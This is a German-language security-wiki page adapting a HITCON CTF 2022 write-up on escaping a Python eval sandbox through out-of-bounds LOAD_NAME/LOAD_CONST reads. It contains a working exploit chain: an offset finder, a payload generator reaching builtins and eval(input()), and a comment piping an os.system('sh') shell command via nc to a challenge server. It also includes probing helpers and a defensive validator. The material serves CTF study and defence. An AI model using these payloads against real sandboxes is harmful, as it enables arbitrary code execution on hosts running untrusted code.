# <span class="translation-source-anchor" id="load_name--load_const-opcode-oob-read"></span>LOAD_NAME / LOAD_CONST-Opcode-OOB-Lesezugriff

{{#include ../../../banners/hacktricks-training.md}}

Diese Seite adaptiert Splitlines ursprünglichen HITCON-CTF-2022-Write-up und Exploit-Chain.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="tldr"></span>Kurzfassung <a href="#tldr-2" id="tldr-2"></a>

Ein Operand von `LOAD_NAME` oder `LOAD_CONST` kann außerhalb eines absichtlich verkürzten `co_names`- oder `co_consts`-Tupels lesen. Bei dieser Challenge werden unerreichbare Dummy-Namen verwendet, bis ein nahegelegener Eintrag ein nützliches Attribut wie `__getattribute__` enthält.<sup>[[1]](#references)</sup>

Der restliche Payload verwendet den so wiederhergestellten Namen erneut, um eine Sandbox-Escape zu erstellen.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="overview"></span>Überblick <a href="#overview-1" id="overview-1"></a>

Der Challenge-Wrapper ist kurz und kompiliert einen Ausdruck, bevor er ihn auswertet:<sup>[[1]](#references)</sup>

```python
source = input('>>> ')
if len(source) > 13337: exit(print(f"{'L':O<13337}NG"))
code = compile(source, '∅', 'eval').replace(co_consts=(), co_names=())
print(eval(code, {'__builtins__': {}}))
```

Die Eingabe wird zu einem Python-Codeobjekt kompiliert. Anschließend ersetzt der Wrapper dessen `co_consts` und `co_names` durch leere Tupel, bevor er `eval` aufruft.<sup>[[1]](#references)[[5]](#references)</sup>

Jede erzeugte Instruktion, die weiterhin auf einen dieser Tabellen zugreift, kann den Interpreter zum Absturz bringen oder einen Zeiger auf ein benachbartes Objekt offenlegen – abhängig vom Build.<sup>[[1]](#references)</sup>

### Lesezugriff außerhalb des gültigen Bereichs <a href="#out-of-bound-read" id="out-of-bound-read"></a>

Wie kommt es zum Segfault?

Bei einem Listenausdruck wie `[a, b, c]` erzeugt der Compiler `LOAD_NAME`-Instruktionen mit aufeinanderfolgenden Operanden:<sup>[[1]](#references)[[2]](#references)</sup>

```
  1           0 LOAD_NAME                0 (a)
              2 LOAD_NAME                1 (b)
              4 LOAD_NAME                2 (c)
              6 BUILD_LIST               3
              8 RETURN_VALUE
```

Wird `co_names` durch `()` ersetzt, enthält der Bytecode weiterhin `LOAD_NAME 2`; ein ungeprüfter Tupelzugriff kann daher einen Zeiger außerhalb des Tupels abrufen, statt `IndexError` auszulösen.<sup>[[1]](#references)[[3]](#references)</sup>

`LOAD_NAME` und `LOAD_CONST` sind hier die zentralen Primitiven: Ihre Integer-Operanden wählen jeweils Einträge in `co_names` und `co_consts` aus.<sup>[[1]](#references)[[2]](#references)</sup>

Beim Dispatch in CPython ruft `LOAD_CONST` den ausgewählten Tupel-Eintrag ab und legt ihn auf den Stack; Release-Builds verwenden einen ungeprüften Tupelzugriff:<sup>[[3]](#references)</sup>

```c
case TARGET(LOAD_CONST): {
    PREDICTED(LOAD_CONST);
    PyObject *value = GETITEM(consts, oparg);
    Py_INCREF(value);
    PUSH(value);
    FAST_DISPATCH();
}
```

Teste auf dem Zielinterpreter steigende `LOAD_NAME`-Operanden, um nützliche Einträge zu ermitteln. Splitline fand in der Challenge-Umgebung nützliche Offsets oberhalb von 700; das Layout hängt jedoch vom Build ab. Ein Debugger kann bei der Untersuchung des umgebenden Speichers helfen.<sup>[[1]](#references)</sup>

### Den Exploit erstellen <a href="#generating-the-exploit" id="generating-the-exploit"></a>

Sobald ein Offset einen nützlichen Namen liefert, platziere den Lesezugriff außerhalb des gültigen Bereichs in einem unerreichbaren Ausdruck und verweise bei einem erreichbaren Attributzugriff auf denselben `co_names`-Slot.<sup>[[1]](#references)</sup>

Liefert Offset 5 beispielsweise `__getattribute__`, behalte diesen Namen in Slot 5, während der falsche Zweig den nützlichen Zugriff ausführt:<sup>[[1]](#references)</sup>

```python
[a,b,c,d,e,__getattribute__] if [] else [
    [].__getattribute__
    # you can get the __getattribute__ method of list object now!
]
```

> Der wiederhergestellte Text muss nicht `__getattribute__` sein; in diesem Slot kann jeder Bezeichner stehen, der für den Payload geeignet ist.<sup>[[1]](#references)</sup>

Der Compiler verwendet denselben `co_names`-Slot erneut, wenn ein Name mehrfach vorkommt, wie die Disassemblierung zeigt:<sup>[[1]](#references)[[2]](#references)</sup>

```python
              0 BUILD_LIST               0
              2 POP_JUMP_IF_FALSE       20
        >>    4 LOAD_NAME                0 (a)
        >>    6 LOAD_NAME                1 (b)
        >>    8 LOAD_NAME                2 (c)
        >>   10 LOAD_NAME                3 (d)
        >>   12 LOAD_NAME                4 (e)
        >>   14 LOAD_NAME                5 (__getattribute__)
             16 BUILD_LIST               6
             18 RETURN_VALUE
             20 BUILD_LIST               0
        >>   22 LOAD_ATTR                5 (__getattribute__)
             24 BUILD_LIST               1
             26 RETURN_VALUE
```

Da `LOAD_ATTR` den Namen ebenfalls über `co_names` auflöst, kann der erreichbare Zweig diesen Slot wiederverwenden. Gepackte Operanden in neueren CPython-Versionen werden in den Versionshinweisen weiter unten beschrieben.<sup>[[1]](#references)[[2]](#references)</sup>

Kleine nichtnegative Ganzzahlen lassen sich ohne Konstanten aus booleschen Ausdrücken erzeugen:<sup>[[1]](#references)</sup>

- 0: nicht \[\[]]
- 1: nicht \[]
- 2: (nicht \[]) + (nicht \[])
- ...

### <span class="translation-source-anchor" id="exploit-script"></span>Exploit-Skript <a href="#exploit-script-1" id="exploit-script-1"></a>

Der ursprüngliche Exploit verwendete Namen statt Konstanten, um die Längenbegrenzung der Challenge einzuhalten.<sup>[[1]](#references)</sup>

Dieser Helfer durchsucht mögliche Namens-Offsets, indem er ein Codeobjekt mit einem leeren `co_names`-Tupel erstellt.<sup>[[1]](#references)</sup>

```python
from types import CodeType
from opcode import opmap
from sys import argv


class MockBuiltins(dict):
    def __getitem__(self, k):
        if type(k) == str:
            return k


if __name__ == '__main__':
    n = int(argv[1])

    code = [
        *([opmap['EXTENDED_ARG'], n // 256]
          if n // 256 != 0 else []),
        opmap['LOAD_NAME'], n % 256,
        opmap['RETURN_VALUE'], 0
    ]

    c = CodeType(
        0, 0, 0, 0, 0, 0,
        bytes(code),
        (), (), (), '<sandbox>', '<eval>', 0, b'', ()
    )

    ret = eval(c, {'__builtins__': MockBuiltins()})
    if ret:
        print(f'{n}: {ret}')

# for i in $(seq 0 10000); do python find.py $i ; done
```

Der folgende Generator ordnet die ermittelten Offsets Namen zu und erzeugt den Payload auf Quelltextebene.<sup>[[1]](#references)</sup>

```python
import sys
import unicodedata


class Generator:
    # get numner
    def __call__(self, num):
        if num == 0:
            return '(not[[]])'
        return '(' + ('(not[])+' * num)[:-1] + ')'

    # get string
    def __getattribute__(self, name):
        try:
            offset = None.__dir__().index(name)
            return f'keys[{self(offset)}]'
        except ValueError:
            offset = None.__class__.__dir__(None.__class__).index(name)
            return f'keys2[{self(offset)}]'


_ = Generator()

names = []
chr_code = 0
for x in range(4700):
    while True:
        chr_code += 1
        char = unicodedata.normalize('NFKC', chr(chr_code))
        if char.isidentifier() and char not in names:
            names.append(char)
            break

offsets = {
    "__delitem__": 2800,
    "__getattribute__": 2850,
    '__dir__': 4693,
    '__repr__': 2128,
}

variables = ('keys', 'keys2', 'None_', 'NoneType',
             'm_repr', 'globals', 'builtins',)

for name, offset in offsets.items():
    names[offset] = name

for i, var in enumerate(variables):
    assert var not in offsets
    names[792 + i] = var


source = f'''[
({",".join(names)}) if [] else [],
None_ := [[]].__delitem__({_(0)}),
keys := None_.__dir__(),
NoneType := None_.__getattribute__({_.__class__}),
keys2 := NoneType.__dir__(NoneType),
get := NoneType.__getattribute__,
m_repr := get(
    get(get([],{_.__class__}),{_.__base__}),
    {_.__subclasses__}
)()[-{_(2)}].__repr__,
globals := get(m_repr, m_repr.__dir__()[{_(6)}]),
builtins := globals[[*globals][{_(7)}]],
builtins[[*builtins][{_(19)}]](
    builtins[[*builtins][{_(28)}]](), builtins
)
]'''.strip().replace('\n', '').replace(' ', '')

print(f"{len(source) = }", file=sys.stderr)
print(source)

# (python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455565758596061626364656667686970717273
```

Im Großen und Ganzen ruft der generierte Payload die globalen Variablen einer Funktion ab, ermittelt `builtins` und ruft `eval(input())` auf.<sup>[[1]](#references)</sup>

```python
getattr = (None).__getattribute__('__class__').__getattribute__
builtins = getattr(
  getattr(
    getattr(
      [].__getattribute__('__class__'),
    '__base__'),
  '__subclasses__'
  )()[-2],
'__repr__').__getattribute__('__globals__')['builtins']
builtins['eval'](builtins['input']())
```

---

### <span class="translation-source-anchor" id="version-notes-and-affected-opcodes-python-311313"></span>Versionshinweise und betroffene Opcodes (Python 3.11–3.13)

- In CPython 3.11–3.13 verwenden Instruktionen weiterhin ganzzahlige Operanden, um Einträge in den Konstanten- und Namenstabellen des Codeobjekts zu indizieren. Ist eines der beiden Tupel kürzer als ein referenzierter Index, kann ein nicht geprüfter Zugriff einen Zeiger auf ein benachbartes Objekt auslesen und abstürzen oder darauf operieren; das genaue Verhalten hängt vom Interpreter-Build ab.<sup>[[2]](#references)[[3]](#references)</sup>
  - `LOAD_CONST consti` und (ab 3.12) `RETURN_CONST consti` lesen `co_consts[consti]`.<sup>[[2]](#references)</sup>
  - Direkte Nutzer der Namenstabelle sind `LOAD_NAME`, `STORE_NAME`, `DELETE_NAME`, `STORE_GLOBAL`, `DELETE_GLOBAL`, `IMPORT_NAME`, `IMPORT_FROM`, `STORE_ATTR`, `DELETE_ATTR`, und (ab 3.12) `LOAD_FROM_DICT_OR_GLOBALS`.<sup>[[2]](#references)</sup>
  - `LOAD_GLOBAL namei` und `LOAD_ATTR namei` verwenden `co_names[namei >> 1]`; das niederwertigste Bit steuert das dokumentierte NULL-/Methodenverhalten. (Ab 3.12) verwendet `LOAD_SUPER_ATTR namei` `co_names[namei >> 2]` und codiert zwei Flags in seinen niederwertigsten Bits.<sup>[[2]](#references)</sup>
- Python 3.11+ führte adaptive/Inline-Caches ein, die versteckte `CACHE`-Einträge zwischen Instruktionen hinzufügen. Bei handgefertigtem Bytecode müssen diese Einträge beim Erstellen von `co_code` berücksichtigt werden.<sup>[[2]](#references)</sup>

Praktische Konsequenz: Bytecode-Layout und ermittelte Offsets sind versions- und buildabhängig. Testen Sie die Technik und jeden generierten Payload mit der Zielversion von CPython, bevor Sie sich darauf verlassen.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="quick-scanner-for-useful-oob-indexes-311312-compatible"></span>Schneller Scanner für nützliche OOB-Indizes (kompatibel mit 3.11+/3.12+)

Wenn Sie lieber direkt im Bytecode nach interessanten Objekten suchen möchten, statt über Quelltext auf höherer Ebene, können Sie minimale Codeobjekte generieren und Indizes per Brute-Force durchsuchen. Der folgende Helfer fügt Inline-Caches gemäß den `dis`-Metadaten des Zielinterpreters ein.<sup>[[2]](#references)</sup>

```python
import dis, types

def assemble(ops):
    # ops: list of (opname, arg) pairs
    cache = bytes([dis.opmap.get("CACHE", 0), 0])
    out = bytearray()
    for op, arg in ops:
        opc = dis.opmap[op]
        out += bytes([opc, arg])
        # Python >=3.11 inserts per-opcode inline cache entries
        ncache = getattr(dis, "_inline_cache_entries", {}).get(opc, 0)
        out += cache * ncache
    return bytes(out)

# Reuse an existing function's code layout to simplify CodeType construction
base = (lambda: None).__code__

# Example: probe co_consts[i] with LOAD_CONST i and return it
# co_consts/co_names are intentionally empty so LOAD_* goes OOB

def probe_const(i):
    code = assemble([
        ("RESUME", 0),          # 3.11+
        ("LOAD_CONST", i),
        ("RETURN_VALUE", 0),
    ])
    c = base.replace(co_code=code, co_consts=(), co_names=())
    try:
        return eval(c)
    except Exception:
        return None

for idx in range(0, 300):
    obj = probe_const(idx)
    if obj is not None:
        print(idx, type(obj), repr(obj)[:80])
```

Hinweise
- Um stattdessen Namen zu untersuchen, ersetzen Sie `LOAD_CONST` durch `LOAD_NAME`/`LOAD_GLOBAL`/`LOAD_ATTR` und passen Sie die Stack-Nutzung sowie den gepackten Operanden für den Ziel-Opcode an.<sup>[[2]](#references)</sup>
- Verwenden Sie `EXTENDED_ARG` oder mehrere Bytes für `arg`, um bei Bedarf Indizes >255 zu erreichen. Dieser Helfer gibt nur das untere Operandenbyte aus; für größere Indizes sind daher eine Konstruktion der Rohbytes oder mehrere Ladevorgänge erforderlich.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="minimal-bytecode-only-rce-pattern-co_consts-oob--builtins--evalinput"></span>Minimales RCE-Muster nur mit Bytecode (co_consts-OOB → builtins → eval/input)

Sobald Sie einen `co_consts`-Index identifiziert haben, der auf das Builtins-Modul verweist, können Sie `eval(input())` rekonstruieren, ohne `co_names` zu verwenden, indem Sie den Stack manipulieren. Das Material zu `awpcode` von B01lers CTF 2024 dokumentiert dasselbe OOB-Lesemuster.<sup>[[4]](#references)</sup>

```python
# Build co_code that:
# 1) LOAD_CONST <builtins_idx> → push builtins module
# 2) Use stack shuffles and BUILD_TUPLE/UNPACK_EX to peel strings like 'input'/'eval'
#    out of objects living nearby in memory (e.g., from method tables),
# 3) BINARY_SUBSCR to do builtins["input"] / builtins["eval"], CALL each, and RETURN_VALUE
# This pattern is the same idea as the high-level exploit above, but expressed in raw bytecode.
```

Dieser reine Stack-Ansatz ist nützlich, wenn eine Challenge Ihnen direkte Kontrolle über `co_code` gibt, zugleich aber `co_consts=()` und `co_names=()` erzwingt; er vermeidet Tricks auf Quelltextebene und kann Payloads klein halten, indem er Bytecode-Stackoperationen und Tupelgeneratoren verwendet.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="defensive-checks-and-mitigations-for-sandboxes"></span>Abwehrprüfungen und Schutzmaßnahmen für Sandboxes

Wenn Sie eine Python-Sandbox schreiben, die nicht vertrauenswürdigen Code kompiliert oder auswertet, sollten Sie sich nicht darauf verlassen, dass CPython die Grenzen von Tupelindizes prüft, die im Bytecode verwendet werden. Validieren Sie Codeobjekte, bevor Sie sie ausführen.<sup>[[2]](#references)[[3]](#references)</sup>

Praktischer Validator (weist Zugriffe außerhalb der Grenzen auf co_consts/co_names zurück).<sup>[[2]](#references)</sup>

```python
import dis

def max_name_index(code):
    max_idx = -1
    direct_name_ops = {
        "LOAD_NAME", "STORE_NAME", "DELETE_NAME", "STORE_GLOBAL", "DELETE_GLOBAL",
        "IMPORT_NAME", "IMPORT_FROM", "STORE_ATTR", "DELETE_ATTR",
        "LOAD_FROM_DICT_OR_GLOBALS",
    }
    for ins in dis.get_instructions(code):
        if ins.opname in direct_name_ops | {"LOAD_ATTR", "LOAD_GLOBAL", "LOAD_SUPER_ATTR"}:
            namei = ins.arg or 0
            # 3.11+: LOAD_ATTR/LOAD_GLOBAL pack one flag; LOAD_SUPER_ATTR packs two.
            if ins.opname in {"LOAD_ATTR", "LOAD_GLOBAL"}:
                namei >>= 1
            elif ins.opname == "LOAD_SUPER_ATTR":
                namei >>= 2
            max_idx = max(max_idx, namei)
    return max_idx

def max_const_index(code):
    return max([ins.arg for ins in dis.get_instructions(code)
                if ins.opname in {"LOAD_CONST", "RETURN_CONST"}] + [-1])

def validate_code_object(code: type((lambda:0).__code__)):
    if max_const_index(code) >= len(code.co_consts):
        raise ValueError("Bytecode refers to const index beyond co_consts length")
    if max_name_index(code) >= len(code.co_names):
        raise ValueError("Bytecode refers to name index beyond co_names length")

# Example use in a sandbox:
# src = input(); c = compile(src, '<sandbox>', 'exec')
# c = c.replace(co_consts=(), co_names=())       # if you really need this, validate first
# validate_code_object(c)
# eval(c, {'__builtins__': {}})
```

Zusätzliche Schutzmaßnahmen
- Erlauben Sie nicht, `CodeType.replace(...)` beliebig auf nicht vertrauenswürdige Eingaben anzuwenden, oder führen Sie strenge Strukturprüfungen am resultierenden Codeobjekt durch.
- Erwägen Sie, nicht vertrauenswürdigen Code in einem separaten Prozess mit Sandboxing auf Betriebssystemebene (seccomp, Job Objects, Container) auszuführen, statt sich auf die Semantik von CPython zu verlassen.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Write-up „V O I D“ von Splitline zu HITCON CTF 2022 (Ursprung dieser Technik und allgemeine Exploit-Kette)](https://blog.splitline.tw/hitcon-ctf-2022/)
- [2] [Python-3.13-Dokumentation zu `dis` (Bytecode-Indizes, gepackte Namensoperanden und Inline-Caches)](https://docs.python.org/3.13/library/dis.html)
- [3] [Tuple-Zugriffsmakros von CPython 3.13.5 (`GETITEM`)](https://github.com/python/cpython/blob/v3.13.5/Python/ceval_macros.h#L133-L143)
- [4] [Write-up zur Challenge `awpcode` bei B01lers CTF 2024 (CygnusX)](https://github.com/b01lers/b01lers-ctf-2024-public/tree/main/misc/awpcode)
- [5] [Python-C-API: Codeobjekte](https://docs.python.org/3/c-api/code.html)

{{#include ../../../banners/hacktricks-training.md}}
